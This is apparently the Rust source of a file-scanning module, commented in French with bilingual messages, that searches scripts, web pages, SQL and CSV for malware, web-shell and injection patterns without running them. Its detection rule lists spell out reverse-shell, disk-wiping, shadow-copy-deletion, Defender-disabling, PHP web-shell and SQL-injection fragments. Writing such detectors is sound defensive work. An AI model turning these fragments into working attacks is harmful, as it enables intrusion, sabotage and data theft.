//! Analyse du contenu des fichiers texte, scripts, PDF, RTF, documents OLE et raccourcis : recherche de motifs
//! typiques de logiciels malveillants, d'injections SQL, de web shells et de documents piégés.
//! Tout est lu **sans jamais exécuter ni interpréter** le fichier.

use super::model::{snippet, Class, Finding, Format, Level};
use multitool_core::i18n::tr;
use multitool_core::tf;

/// Texte lisible d'un fichier (UTF-8, UTF-16 avec ou sans marque d'ordre, sinon latin-1), 8 Mo au plus.
pub fn text_view(bytes: &[u8]) -> Option<String> {
    let b = &bytes[..bytes.len().min(8 * 1024 * 1024)];
    // UTF-16 LE sans marque d'ordre : plus d'un tiers des octets de rang impair sont nuls (texte latin) et le premier ne l'est pas
    // (sinon ce serait du UTF-16 BE).
    if b.starts_with(&[0xFF, 0xFE]) || (b.len() > 8 && b.iter().skip(1).step_by(2).filter(|&&x| x == 0).count() * 3 > b.len() / 2 && b[0] != 0) {
        let units: Vec<u16> = b.chunks_exact(2).map(|c| u16::from_le_bytes([c[0], c[1]])).collect();
        return Some(String::from_utf16_lossy(&units).trim_start_matches('\u{feff}').to_string());
    }
    if b.starts_with(&[0xFE, 0xFF]) {
        let units: Vec<u16> = b.chunks_exact(2).map(|c| u16::from_be_bytes([c[0], c[1]])).collect();
        return Some(String::from_utf16_lossy(&units).trim_start_matches('\u{feff}').to_string());
    }
    let head = &b[..b.len().min(4096)];
    // Plus de 2 % d'octets nuls dans les 4 premiers Kio : fichier binaire, pas du texte.
    if head.iter().filter(|&&x| x == 0).count() * 50 > head.len().max(1) {
        return None;
    }
    Some(String::from_utf8_lossy(b).trim_start_matches('\u{feff}').to_string())
}

/// Nombre d'occurrences (non chevauchantes) de `needle` dans `hay`.
fn count(hay: &str, needle: &str) -> usize {
    hay.matches(needle).count()
}

/// Position de la première occurrence parmi plusieurs motifs (la plus proche du début) ; `None` si aucun n'est présent.
fn any(hay: &str, needles: &[&str]) -> Option<usize> {
    needles.iter().filter_map(|n| hay.find(n)).min()
}

/// Environ 90 caractères autour d'une position (en minuscules : l'extrait sert d'indice, pas de citation exacte).
fn around(hay: &str, pos: usize) -> String {
    let mut start = pos.saturating_sub(15);
    while start > 0 && !hay.is_char_boundary(start) {
        start -= 1;
    }
    let mut end = (pos + 75).min(hay.len());
    while end < hay.len() && !hay.is_char_boundary(end) {
        end += 1;
    }
    snippet(&hay[start..end])
}

/// Règle de détection : un seul des `needles` (comparés au texte en minuscules) suffit à produire un constat de gravité `level`
/// avec son explication (`detail`) et son conseil (`advice`).
struct Rule {
    needles: &'static [&'static str],
    level: Level,
    title: &'static str,
    detail: &'static str,
    advice: &'static str,
}

/// Conseil par défaut pour un script suspect.
fn advice_script() -> &'static str {
    tr("Ne l'exécutez pas. Ouvrez-le dans un éditeur de texte pour le lire, ou analysez-le dans une machine virtuelle.", "Do not run it. Open it in a text editor to read it, or analyse it in a virtual machine.")
}

/// Motifs de scripts malveillants (PowerShell, batch, VBS/JS, shell, Python). Comparés au texte passé en minuscules :
/// les motifs doivent donc être écrits en minuscules.
fn script_rules() -> Vec<Rule> {
    vec![
    Rule { needles: &["-encodedcommand", " -enc ", " -ec ", "-e jab", "-enc jab"], level: Level::High, title: tr("PowerShell : commande encodée", "PowerShell: encoded command"), detail: tr("La commande est cachée en Base64 pour échapper à la lecture et aux antivirus ; les scripts honnêtes n'en ont presque jamais besoin.", "The command is hidden in Base64 to escape reading and antivirus software; honest scripts almost never need this."), advice: advice_script() },
    Rule { needles: &["frombase64string("], level: Level::Medium, title: tr("Décodage Base64 dans le script", "Base64 decoding in the script"), detail: tr("Le script décode des données cachées avant de les utiliser : fréquent dans les chargeurs de logiciels malveillants.", "The script decodes hidden data before using it: common in malware loaders."), advice: advice_script() },
    Rule { needles: &["invoke-expression", "iex(", "iex (", "| iex", "|iex"], level: Level::High, title: tr("PowerShell : exécution de texte comme code", "PowerShell: text executed as code"), detail: tr("Invoke-Expression exécute n'importe quel texte reçu ou décodé comme une commande.", "Invoke-Expression runs any text received or decoded as a command."), advice: advice_script() },
    Rule { needles: &["downloadstring(", "downloadfile(", "downloaddata(", "invoke-webrequest", "invoke-restmethod", "start-bitstransfer", "net.webclient"], level: Level::Medium, title: tr("Téléchargement depuis Internet", "Download from the Internet"), detail: tr("Le script va chercher d'autres fichiers sur Internet, ce qui est la première étape de la plupart des infections.", "The script fetches other files from the Internet, which is the first step of most infections."), advice: tr("Relevez l'adresse visée et ne l'ouvrez pas.", "Note the address it points to and do not open it.") },
    Rule { needles: &["-windowstyle hidden", "-w hidden", "-windowstyle h ", "-nop -w", "createnowindow"], level: Level::Medium, title: tr("Exécution cachée", "Hidden execution"), detail: tr("La fenêtre de commande est masquée pour que vous ne voyiez rien.", "The command window is hidden so that you see nothing."), advice: advice_script() },
    Rule { needles: &["-executionpolicy bypass", "-ep bypass", "-exec bypass", "set-executionpolicy bypass", "set-executionpolicy unrestricted"], level: Level::Medium, title: tr("Contournement de la politique PowerShell", "PowerShell policy bypass"), detail: tr("Le script désactive la protection qui limite l'exécution des scripts.", "The script disables the protection that limits script execution."), advice: advice_script() },
    Rule { needles: &["add-mppreference -exclusion", "set-mppreference -disable", "disablerealtimemonitoring", "disableantispyware"], level: Level::Critical, title: tr("Désactivation ou contournement de l'antivirus", "Antivirus disabled or bypassed"), detail: tr("Le script ajoute des exclusions à Microsoft Defender ou le désactive : un programme honnête n'a aucune raison de le faire.", "The script adds exclusions to Microsoft Defender or turns it off: an honest program has no reason to do that."), advice: tr("Ne l'exécutez pas. Si c'est déjà fait, vérifiez les exclusions Defender et lancez un scan complet.", "Do not run it. If it has already been done, check the Defender exclusions and run a full scan.") },
    Rule { needles: &["[reflection.assembly]::load", "assembly.load(", "[system.reflection.assembly]::load"], level: Level::High, title: tr("Chargement de code en mémoire", "Code loaded into memory"), detail: tr("Un programme est chargé directement en mémoire, sans fichier, pour éviter les antivirus.", "A program is loaded straight into memory, without a file, to avoid antivirus software."), advice: advice_script() },
    Rule { needles: &["virtualalloc", "writeprocessmemory", "createremotethread", "ntcreatethreadex"], level: Level::High, title: tr("Injection de code dans la mémoire", "Code injection into memory"), detail: tr("Appels système utilisés pour exécuter du code étranger dans un autre programme.", "System calls used to run foreign code inside another program."), advice: advice_script() },
    Rule { needles: &["certutil -urlcache", "certutil.exe -urlcache", "certutil -decode", "certutil -f -decode", "bitsadmin /transfer", "bitsadmin /create"], level: Level::High, title: tr("Outil Windows détourné pour télécharger ou décoder", "Windows tool hijacked to download or decode"), detail: tr("certutil et bitsadmin sont des outils légitimes souvent détournés pour récupérer et décoder des fichiers malveillants.", "certutil and bitsadmin are legitimate tools often hijacked to fetch and decode malicious files."), advice: advice_script() },
    Rule { needles: &["mshta ", "mshta.exe", "regsvr32 /s /n /u /i:", "regsvr32 /u /s /i:http", "rundll32 javascript:", "wmic process call create"], level: Level::High, title: tr("Lancement détourné d'un composant Windows", "Hijacked launch of a Windows component"), detail: tr("Technique courante pour exécuter du code distant en passant par un outil système de confiance.", "A common technique for running remote code through a trusted system tool."), advice: advice_script() },
    Rule { needles: &["vssadmin delete shadows", "vssadmin.exe delete shadows", "wmic shadowcopy delete", "bcdedit /set {default} recoveryenabled no", "wbadmin delete catalog", "delete shadows /all"], level: Level::Critical, title: tr("Destruction des copies de sauvegarde Windows", "Windows backup copies destroyed"), detail: tr("Supprimer les clichés instantanés empêche de restaurer ses fichiers : c'est la signature des rançongiciels.", "Deleting shadow copies prevents restoring one's files: this is the signature of ransomware."), advice: tr("N'exécutez surtout pas ce fichier. Isolez la machine du réseau s'il a déjà été lancé.", "Absolutely do not run this file. Isolate the machine from the network if it has already been launched.") },
    Rule { needles: &["netsh advfirewall set allprofiles state off", "netsh firewall set opmode disable", "netsh advfirewall firewall add rule"], level: Level::High, title: tr("Modification du pare-feu", "Firewall modification"), detail: tr("Le script ouvre ou désactive le pare-feu Windows.", "The script opens or disables the Windows firewall."), advice: advice_script() },
    Rule { needles: &["currentversion\\run", "currentversion/run", "schtasks /create", "schtasks.exe /create", "register-scheduledtask", "new-service ", "sc create ", "startup\\"], level: Level::Medium, title: tr("Persistance : démarrage automatique", "Persistence: automatic start"), detail: tr("Le script s'installe pour se relancer à chaque démarrage (clé Run, tâche planifiée, service ou dossier Démarrage).", "The script installs itself to relaunch at every start (Run key, scheduled task, service or Startup folder)."), advice: advice_script() },
    Rule { needles: &["wscript.shell", "shell.application", "createobject(\"wscript", "createobject('wscript", "shellexecute", ".run(\"cmd", ".exec(\"cmd"], level: Level::Medium, title: tr("Lancement de programmes (WScript)", "Program launch (WScript)"), detail: tr("Le script pilote le système pour lancer d'autres programmes.", "The script drives the system to launch other programs."), advice: advice_script() },
    Rule { needles: &["adodb.stream", "msxml2.xmlhttp", "microsoft.xmlhttp", "winhttp.winhttprequest", "msxml2.serverxmlhttp"], level: Level::Medium, title: tr("Téléchargement et écriture de fichier (WScript)", "Download and file write (WScript)"), detail: tr("Combinaison classique d'un chargeur VBScript / JScript : télécharger puis écrire un fichier sur le disque.", "A classic VBScript / JScript loader combination: download, then write a file to disk."), advice: advice_script() },
    Rule { needles: &["/dev/tcp/", "bash -i >&", "nc -e /bin", "nc -c /bin", "ncat -e", "mkfifo /tmp/", "socat exec:", "socat tcp"], level: Level::Critical, title: tr("Shell à distance (porte dérobée)", "Remote shell (backdoor)"), detail: tr("Le script ouvre une connexion pour donner le contrôle de la machine à un tiers.", "The script opens a connection to give a third party control of the machine."), advice: tr("N'exécutez pas ce fichier. Si c'est fait, coupez le réseau de la machine et faites-la analyser.", "Do not run this file. If it has been run, cut the machine off from the network and have it analysed.") },
    Rule { needles: &["curl -s", "curl http", "wget http", "wget -q", "wget -o-", "curl -fssl", "curl -fsSL"], level: Level::Low, title: tr("Téléchargement en ligne de commande", "Command-line download"), detail: tr("Le script télécharge un fichier avec curl ou wget.", "The script downloads a file with curl or wget."), advice: tr("Vérifiez l'adresse téléchargée avant d'exécuter.", "Check the downloaded address before running.") },
    Rule { needles: &["| sh", "|sh\n", "| bash", "|bash", "| sudo sh", "| sudo bash", "base64 -d |", "base64 --decode |"], level: Level::High, title: tr("Exécution directe de ce qui est téléchargé ou décodé", "Direct execution of what is downloaded or decoded"), detail: tr("Le résultat d'un téléchargement ou d'un décodage est transmis directement à l'interpréteur de commandes, sans possibilité de le relire.", "The result of a download or decoding is passed straight to the command interpreter, with no chance to read it first."), advice: advice_script() },
    Rule { needles: &["rm -rf /", "rm -rf ~", "rm -rf --no-preserve-root", "mkfs.", ":(){ :|:& };:", "dd if=/dev/zero of=/dev/sd", "dd if=/dev/urandom of=/dev/"], level: Level::Critical, title: tr("Commande destructrice", "Destructive command"), detail: tr("Efface ou écrase le disque ou le dossier personnel.", "Erases or overwrites the disk or the home folder."), advice: tr("N'exécutez pas ce fichier.", "Do not run this file.") },
    Rule { needles: &["chmod +x /tmp", "chmod 777 /tmp", "crontab -", "/etc/cron", "authorized_keys", "ld_preload"], level: Level::Medium, title: tr("Persistance ou accès Linux", "Persistence or access on Linux"), detail: tr("Le script ajoute une tâche cron, une clé SSH ou un préchargement de bibliothèque : manières de rester sur la machine.", "The script adds a cron job, an SSH key or a library preload: ways of staying on the machine."), advice: advice_script() },
    Rule { needles: &["pickle.loads", "os.system(", "subprocess.popen(", "subprocess.call(", "exec(base64", "exec(compile(", "eval(base64", "__import__('os').system", "socket.socket(socket.af_inet"], level: Level::Medium, title: tr("Python : exécution de commandes ou de code caché", "Python: command execution or hidden code"), detail: tr("Appel de commandes système ou exécution de code décodé.", "Calls system commands or runs decoded code."), advice: tr("Lisez le script en entier avant de l'exécuter.", "Read the whole script before running it.") },
    Rule { needles: &["eval(function(p,a,c,k,e", "eval(unescape(", "document.write(unescape(", "eval(atob(", "new function(atob(", "string.fromcharcode(", "wscript.echo(unescape"], level: Level::Medium, title: tr("JavaScript obfusqué", "Obfuscated JavaScript"), detail: tr("Code volontairement illisible (empaqueté, encodé en %xx ou construit caractère par caractère).", "Deliberately unreadable code (packed, %xx-encoded or built character by character)."), advice: tr("Ne l'ouvrez pas dans un navigateur ni avec Windows Script Host.", "Do not open it in a browser or with Windows Script Host.") },
    ]
}

/// Motifs de web shells (PHP, ASP, JSP) ; même convention de minuscules que `script_rules()`.
fn webshell_rules() -> Vec<Rule> {
    vec![
    Rule { needles: &["eval($_post", "eval($_get", "eval($_request", "eval($_cookie", "eval(stripslashes($_", "eval(base64_decode($_", "assert($_post", "assert($_get", "assert($_request", "eval(gzinflate(base64_decode", "eval(str_rot13(", "eval(gzuncompress(base64_decode"], level: Level::Critical, title: tr("Web shell PHP (exécution de code reçu)", "PHP web shell (execution of received code)"), detail: tr("Le fichier exécute du code envoyé par une requête web : il donne à son auteur le contrôle du serveur.", "The file runs code sent by a web request: it gives its author control of the server."), advice: tr("Ne le déposez sur aucun serveur. S'il est déjà en ligne, retirez-le et analysez le serveur.", "Do not put it on any server. If it is already online, remove it and analyse the server.") },
    Rule { needles: &["system($_", "shell_exec($_", "passthru($_", "exec($_", "popen($_", "proc_open($_", "`$_get", "`$_post"], level: Level::Critical, title: tr("Web shell PHP (commande système)", "PHP web shell (system command)"), detail: tr("Le fichier lance une commande système choisie par le visiteur.", "The file runs a system command chosen by the visitor."), advice: tr("Ne le déposez sur aucun serveur.", "Do not put it on any server.") },
    Rule { needles: &["preg_replace(\"/.*/e\"", "preg_replace('/.*/e'", "create_function(", "call_user_func($_", "array_map($_post", "usort($_"], level: Level::High, title: tr("PHP : exécution de code dynamique", "PHP: dynamic code execution"), detail: tr("Fonctions souvent détournées pour exécuter du code reçu en paramètre.", "Functions often hijacked to run code received as a parameter."), advice: tr("Relisez attentivement ce fichier avant tout usage.", "Read this file carefully before any use.") },
    Rule { needles: &["eval(request", "execute(request", "eval request(", "execute request(", "eval(request.form", "<%eval", "<% eval"], level: Level::Critical, title: tr("Web shell ASP", "ASP web shell"), detail: tr("Le fichier exécute du code envoyé dans la requête web.", "The file runs code sent in the web request."), advice: tr("Ne le déposez sur aucun serveur.", "Do not put it on any server.") },
    Rule { needles: &["runtime.getruntime().exec(", "processbuilder(request", "getparameter(\"cmd\")", "getparameter(\"c\")"], level: Level::High, title: tr("JSP : exécution de commande", "JSP: command execution"), detail: tr("Le fichier lance un programme à partir d'un paramètre de la requête web : motif de web shell.", "The file launches a program from a web-request parameter: a web shell pattern."), advice: tr("Ne le déposez sur aucun serveur.", "Do not put it on any server.") },
    ]
}

/// Injections SQL et instructions SQL dangereuses.
struct SqlPattern {
    needles: &'static [&'static str],
    /// Vrai : constat de gravité Élevée ; faux : Moyenne.
    dangerous: bool,
    label: &'static str,
}

/// Familles de motifs d'injection SQL, recherchés dans le texte en minuscules.
fn sql_patterns() -> Vec<SqlPattern> {
    vec![
    SqlPattern { needles: &["' or '1'='1", "' or 1=1", "\" or \"\"=\"", "' or 'a'='a", "') or ('1'='1", "or 1=1--", "or 1=1 --", "' or ''='", "admin'--", "admin' --", "' or true--"], dangerous: false, label: tr("contournement d'authentification (' OR 1=1)", "authentication bypass (' OR 1=1)") },
    SqlPattern { needles: &["union select", "union all select", "union%20select", "union/**/select"], dangerous: false, label: tr("UNION SELECT (lecture d'autres tables)", "UNION SELECT (reading other tables)") },
    SqlPattern { needles: &["; drop table", ";drop table", "; drop database", ";drop database", "; shutdown", "; delete from", "; truncate table", "'; drop", "\"; drop"], dangerous: true, label: tr("destruction de données (DROP, DELETE, TRUNCATE)", "data destruction (DROP, DELETE, TRUNCATE)") },
    SqlPattern { needles: &["xp_cmdshell", "sp_oacreate", "sp_configure", "exec master..", "exec(@", "openrowset(", "sp_adduser"], dangerous: true, label: tr("exécution de commandes sur le serveur SQL (xp_cmdshell…)", "command execution on the SQL server (xp_cmdshell…)") },
    SqlPattern { needles: &["into outfile", "into dumpfile", "load_file(", "load data infile", "copy (select", "from program '", "pg_read_file(", "lo_import(", "utl_file.", "attach database"], dangerous: true, label: tr("lecture ou écriture de fichiers par la base", "reading or writing files through the database") },
    SqlPattern { needles: &["sleep(", "benchmark(", "waitfor delay", "pg_sleep(", "dbms_pipe.receive_message"], dangerous: false, label: tr("injection « aveugle » par temporisation (SLEEP, WAITFOR)", "“blind” injection by timing (SLEEP, WAITFOR)") },
    SqlPattern { needles: &["information_schema.", "sqlite_master", "sys.tables", "sys.objects", "pg_catalog.", "all_tables"], dangerous: false, label: tr("exploration de la structure de la base", "exploring the structure of the database") },
    SqlPattern { needles: &["extractvalue(", "updatexml(", "convert(int,", "cast(@@version", "@@version", "version()--", "group_concat("], dangerous: false, label: tr("extraction d'informations par message d'erreur", "extracting information through error messages") },
    ]
}

/// Instructions sensibles d'un script SQL : (motifs, gravité, description reprise dans le message).
fn sql_dump_rules() -> Vec<(&'static [&'static str], Level, &'static str)> {
    vec![
    (&["drop database", "drop schema"], Level::Medium, tr("supprime une base entière", "removes a whole database")),
    (&["drop table"], Level::Low, "supprime des tables"),
    (&["grant all", "create user", "alter user", "create role", "set password", "identified by"], Level::Medium, tr("crée des comptes ou donne des droits", "creates accounts or grants rights")),
    (&["create trigger", "create procedure", "create function", "create event"], Level::Low, tr("crée du code exécuté dans la base (déclencheurs, procédures)", "creates code run inside the database (triggers, procedures)")),
    (&["load_extension", "create extension", "install plugin", "install component"], Level::Medium, tr("charge du code externe dans la base", "loads external code into the database")),
    ]
}

/// Constats SQL à partir du texte en minuscules : un par famille d'injection trouvée, un constat de synthèse dès 3 familles,
/// et, pour un script SQL (extension `sql`, `create table` ou `insert into`), les instructions de `sql_dump_rules()`.
fn sql_findings(lower: &str, ext: &str) -> Vec<Finding> {
    let mut out = Vec::new();
    let patterns = sql_patterns();
    let mut hits: Vec<(&SqlPattern, usize, String)> = Vec::new();
    for p in &patterns {
        let total: usize = p.needles.iter().map(|n| count(lower, n)).sum();
        if total > 0 {
            let pos = any(lower, p.needles).unwrap_or(0);
            hits.push((p, total, around(lower, pos)));
        }
    }
    for (p, total, example) in &hits {
        let level = if p.dangerous { Level::High } else { Level::Medium };
        out.push(Finding::new(
            level,
            &tf!("Injection SQL : {}", "SQL injection: {}", p.label),
            tf!("{total} occurrence(s). Exemple : « {example} ». Un fichier n'exécute pas du SQL tout seul : le risque apparaît quand son contenu est saisi dans un formulaire, importé ou collé dans une application ou une base de données.", "{total} occurrence(s). Example: “{example}”. A file does not run SQL by itself: the risk appears when its content is typed into a form, imported, or pasted into an application or a database."),
            tr("N'importez pas ce contenu dans une base ou une application web. S'il vient d'un export, vérifiez sa source.", "Do not import this content into a database or a web application. If it comes from an export, check its source."),
        ));
    }
    if hits.len() >= 3 {
        out.push(Finding::new(Level::High, tr("Plusieurs techniques d'injection SQL réunies", "Several SQL injection techniques together"), tf!("{} familles d'injection différentes dans le même fichier : ce n'est pas un hasard, c'est probablement une liste d'attaque ou un outil d'exploitation.", "{} different injection families in the same file: this is no coincidence, it is probably an attack list or an exploitation tool.", hits.len()), tr("Traitez ce fichier comme un outil d'attaque.", "Treat this file as an attack tool.")));
    }
    if ext == "sql" || lower.contains("create table") || lower.contains("insert into") {
        for (needles, level, what) in sql_dump_rules() {
            let total: usize = needles.iter().map(|n| count(lower, n)).sum();
            if total > 0 {
                let pos = any(lower, needles).unwrap_or(0);
                out.push(Finding::new(level, tr("Script SQL : instruction sensible", "SQL script: sensitive statement"), tf!("Ce script {what} ({total}×). Exemple : « {} ».", "This script {what} ({total}×). Example: “{}”.", around(lower, pos)), tr("Relisez le script avant de l'importer, et faites-le d'abord sur une copie de la base.", "Read the script before importing it, and do it on a copy of the database first.")));
            }
        }
    }
    out
}

/// Injection de formules dans un tableur (CSV) : =cmd|…, =HYPERLINK(…), @SUM(…).
fn csv_findings(text: &str, ext: &str) -> Vec<Finding> {
    if !matches!(ext, "csv" | "tsv" | "txt" | "xls" | "") && !text.lines().take(5).any(|l| l.contains(',') || l.contains(';') || l.contains('\t')) {
        return Vec::new();
    }
    let mut dde = 0;
    let mut network = 0;
    let mut sample = String::new();
    for line in text.lines().take(200_000) {
        for cell in line.split([',', ';', '\t']) {
            let c = cell.trim().trim_matches('"');
            let low = c.to_lowercase();
            // Une formule commence par `=`, `+`, `-` ou `@` ; les simples nombres négatifs ou signés sont écartés ensuite, car seuls
            // les motifs DDE ou réseau ci-dessous sont retenus.
            if !(c.starts_with('=') || c.starts_with('+') || c.starts_with('-') || c.starts_with('@')) {
                continue;
            }
            let danger = low.contains("|'") || low.contains("|\"") || low.contains("cmd|") || low.contains("powershell|") || low.contains("mshta|") || low.contains("dde(") || low.contains("ddeauto");
            let net = low.starts_with("=hyperlink(") || low.starts_with("=webservice(") || low.starts_with("=importxml(") || low.starts_with("=importdata(") || low.starts_with("=image(\"http");
            if danger {
                dde += 1;
                if sample.is_empty() {
                    sample = snippet(c);
                }
            } else if net {
                network += 1;
                if sample.is_empty() {
                    sample = snippet(c);
                }
            }
        }
    }
    let mut out = Vec::new();
    if dde > 0 {
        out.push(Finding::new(Level::High, tr("Injection de formule (CSV) : exécution de commande", "Formula injection (CSV): command execution"), tf!("{dde} cellule(s) lancent une commande à l'ouverture dans Excel ou LibreOffice (DDE). Exemple : « {sample} ».", "{dde} cell(s) launch a command when opened in Excel or LibreOffice (DDE). Example: “{sample}”."), tr("N'ouvrez pas ce fichier dans un tableur. Lisez-le dans un éditeur de texte.", "Do not open this file in a spreadsheet. Read it in a text editor.")));
    }
    if network > 0 {
        out.push(Finding::new(Level::Medium, tr("Injection de formule (CSV) : accès réseau", "Formula injection (CSV): network access"), tf!("{network} cellule(s) envoient des données ou appellent un site à l'ouverture (HYPERLINK, WEBSERVICE…). Exemple : « {sample} ».", "{network} cell(s) send data or call a site when opened (HYPERLINK, WEBSERVICE…). Example: “{sample}”."), tr("Ouvrez-le avec les liens externes désactivés, ou lisez-le dans un éditeur de texte.", "Open it with external links disabled, or read it in a text editor.")));
    }
    out
}

/// Constats pour une page HTML/SVG/XML/HTA (texte en minuscules) : JavaScript actif, accès aux cookies ou au réseau,
/// iframe invisible, entité externe XXE, application HTA.
fn html_findings(lower: &str, ext: &str) -> Vec<Finding> {
    let mut out = Vec::new();
    if lower.contains("<script") || lower.contains("javascript:") || lower.contains("onerror=") || lower.contains("onload=") {
        let steal = lower.contains("document.cookie") || lower.contains("localstorage") || lower.contains("xmlhttprequest") || lower.contains("fetch(") || lower.contains("navigator.sendbeacon");
        let hidden = lower.contains("<iframe") && (lower.contains("width=\"0\"") || lower.contains("height=\"0\"") || lower.contains("display:none") || lower.contains("visibility:hidden"));
        let (level, title) = if steal { (Level::High, tr("Script de page web qui lit des données ou contacte un serveur", "Web page script that reads data or contacts a server")) } else { (Level::Low, tr("Page avec du code actif (JavaScript)", "Page with active code (JavaScript)")) };
        out.push(Finding::new(level, title, if steal { tr("Le script accède aux cookies ou au stockage du navigateur, ou envoie des requêtes : motif d'injection XSS ou d'hameçonnage.", "The script accesses cookies or browser storage, or sends requests: a pattern of XSS injection or phishing.") } else { tr("La page exécute du JavaScript à l'ouverture (normal pour un site, inhabituel pour un document reçu).", "The page runs JavaScript when opened (normal for a website, unusual for a received document).") }, tr("Ouvrez-la dans un éditeur de texte plutôt que dans un navigateur.", "Open it in a text editor rather than in a browser.")));
        if hidden {
            out.push(Finding::new(Level::High, tr("Cadre invisible (iframe)", "Invisible frame (iframe)"), tr("Une iframe de taille nulle ou masquée charge un autre site à votre insu.", "A zero-size or hidden iframe loads another site without your knowledge."), tr("N'ouvrez pas cette page.", "Do not open this page.")));
        }
        if ext == "svg" {
            out.push(Finding::new(Level::Medium, tr("Image SVG contenant du code", "SVG image containing code"), tr("Un SVG peut embarquer du JavaScript qui s'exécute à l'ouverture dans le navigateur.", "An SVG can embed JavaScript that runs when it is opened in the browser."), tr("Ne l'ouvrez pas dans un navigateur.", "Do not open it in a browser.")));
        }
    }
    if lower.contains("<!entity") && (lower.contains(" system ") || lower.contains(" public ")) {
        out.push(Finding::new(Level::High, tr("XML : entité externe (XXE)", "XML: external entity (XXE)"), tr("Le fichier déclare une entité qui fait lire un fichier local ou une adresse réseau à l'application qui l'ouvre.", "The file declares an entity that makes the application opening it read a local file or a network address."), tr("Ne le faites pas analyser par une application sans désactiver les entités externes.", "Do not have it parsed by an application without disabling external entities.")));
    }
    if lower.contains("<hta:application") {
        out.push(Finding::new(Level::High, tr("Application HTML (HTA)", "HTML application (HTA)"), tr("Un fichier HTA s'exécute avec les droits complets de l'utilisateur, sans les restrictions d'un navigateur.", "An HTA file runs with the user's full rights, without the restrictions of a browser."), tr("Ne l'ouvrez pas.", "Do not open it.")));
    }
    out
}

/// Détecte l'obfuscation : bloc contigu de ≥ 400 caractères Base64/hexadécimaux, ligne de plus de 5000 caractères,
/// ou texte reconstruit à partir de codes (`Chr`, `\x`, `fromCharCode`).
fn obfuscation_findings(text: &str, lower: &str) -> Vec<Finding> {
    let mut out = Vec::new();
    let longest = text.lines().map(|l| l.len()).max().unwrap_or(0);
    let mut blob = 0usize;
    let mut run = 0usize;
    for c in text.bytes() {
        // Alphabet Base64 (avec `+`, `/` et `=`) : une longue suite sans espace évoque une charge utile encodée.
        if c.is_ascii_alphanumeric() || c == b'+' || c == b'/' || c == b'=' {
            run += 1;
            blob = blob.max(run);
        } else {
            run = 0;
        }
    }
    if blob >= 400 {
        out.push(Finding::new(Level::Medium, tr("Bloc de données encodées", "Block of encoded data"), tf!("Une suite de {blob} caractères sans espace (Base64 ou hexadécimal probable) : charge utile cachée ou fichier embarqué.", "A run of {blob} characters with no spaces (probably Base64 or hexadecimal): hidden payload or embedded file."), tr("Ne l'exécutez pas. Décodez ce bloc dans un outil sûr pour voir ce qu'il contient.", "Do not run it. Decode this block in a safe tool to see what it contains.")));
    } else if longest > 5000 {
        out.push(Finding::new(Level::Low, tr("Ligne anormalement longue", "Abnormally long line"), tf!("Une ligne de {longest} caractères : typique d'un code compressé ou obfusqué.", "A line of {longest} characters: typical of compressed or obfuscated code."), tr("Lisez le fichier avec prudence.", "Read the file with caution.")));
    }
    let chr = count(lower, "chr(") + count(lower, "chrw(");
    let hex = count(lower, "\\x") + count(lower, "%u00");
    let fromchar = count(lower, "fromcharcode");
    if chr > 60 || hex > 150 || fromchar > 20 {
        out.push(Finding::new(Level::Medium, tr("Chaînes construites caractère par caractère", "Strings built character by character"), tr("Le texte est reconstitué à partir de codes (Chr, \\x, fromCharCode) pour éviter d'être reconnu : technique d'obfuscation.", "The text is rebuilt from codes (Chr, \\x, fromCharCode) to avoid being recognised: an obfuscation technique."), tr("Ne l'exécutez pas.", "Do not run it.")));
    }
    out
}

/// Analyse d'un fichier texte, script, page ou tableur.
pub fn analyze_text(bytes: &[u8], ext: &str, class: Class, format: Format) -> Vec<Finding> {
    let Some(text) = text_view(bytes) else { return Vec::new() };
    let lower = text.to_lowercase();
    let mut out = Vec::new();
    let scripty = class == Class::Script || matches!(ext, "bat" | "cmd" | "ps1" | "vbs" | "js" | "sh" | "py" | "hta" | "wsf" | "php" | "asp" | "aspx" | "jsp" | "reg" | "inf" | "sct");
    let mut download = false;
    let mut execute = false;
    for rule in script_rules().iter().chain(webshell_rules().iter()) {
        let total: usize = rule.needles.iter().map(|n| count(&lower, n)).sum();
        if total == 0 {
            continue;
        }
        // Les motifs de script sur du texte simple sont très fréquents dans la documentation : on est plus prudent.
        let level = if !scripty && class == Class::Text && rule.level < Level::Medium { Level::Low } else { rule.level };
        // Mémorise si le script télécharge et exécute, pour le constat de synthèse « Télécharge puis exécute » plus bas.
        // Les titres sont reconnus dans les deux langues (ils suivent la langue courante).
        if ["Téléchargement", "Download"].iter().any(|t| rule.title.starts_with(t)) {
            download = true;
        }
        if ["PowerShell : exécution", "PowerShell: text executed", "Exécution directe", "Direct execution", "Lancement", "Program launch", "Hijacked launch"].iter().any(|t| rule.title.starts_with(t)) {
            execute = true;
        }
        let pos = any(&lower, rule.needles).unwrap_or(0);
        out.push(Finding::new(level, rule.title, tf!("{} Repéré {total}× ; exemple : « {} ».", "{} Spotted {total}×; example: “{}”.", rule.detail, around(&lower, pos)), rule.advice));
    }
    if download && execute && scripty {
        out.push(Finding::new(Level::Critical, tr("Télécharge puis exécute", "Downloads then runs"), tr("Le script combine un téléchargement et une exécution : c'est le schéma d'un chargeur (« dropper ») de logiciel malveillant.", "The script combines a download and an execution: this is the pattern of a malware loader (“dropper”)."), tr("Ne l'exécutez pas. Relevez les adresses visées et signalez-les.", "Do not run it. Note the addresses it points to and report them.")));
    }
    out.extend(sql_findings(&lower, ext));
    out.extend(csv_findings(&text, ext));
    if matches!(format, Format::Html) || matches!(ext, "html" | "htm" | "svg" | "xml" | "hta" | "xhtml") {
        out.extend(html_findings(&lower, ext));
    }
    if scripty || class == Class::Text {
        out.extend(obfuscation_findings(&text, &lower));
    }
    out
}

/// Nombre d'occurrences d'une séquence d'octets (fenêtre glissante : les chevauchements sont comptés).
fn contains(bytes: &[u8], needle: &[u8]) -> usize {
    if needle.is_empty() || bytes.len() < needle.len() {
        return 0;
    }
    bytes.windows(needle.len()).filter(|w| *w == needle).count()
}

/// Encode en UTF-16 petit-boutien, forme sous laquelle les documents Office stockent souvent leurs chaînes.
fn wide(s: &str) -> Vec<u8> {
    s.encode_utf16().flat_map(|c| c.to_le_bytes()).collect()
}

/// Vrai si le texte figure dans les octets, en ASCII/UTF-8 ou en UTF-16 petit-boutien.
fn seen(bytes: &[u8], s: &str) -> bool {
    contains(bytes, s.as_bytes()) > 0 || contains(bytes, &wide(s)) > 0
}

/// Noms de procédures VBA exécutées automatiquement à l'ouverture ou à la fermeture du document.
const MACRO_AUTO: &[&str] = &["AutoOpen", "Auto_Open", "AutoExec", "AutoClose", "Document_Open", "Workbook_Open", "Document_Close", "Workbook_BeforeClose"];
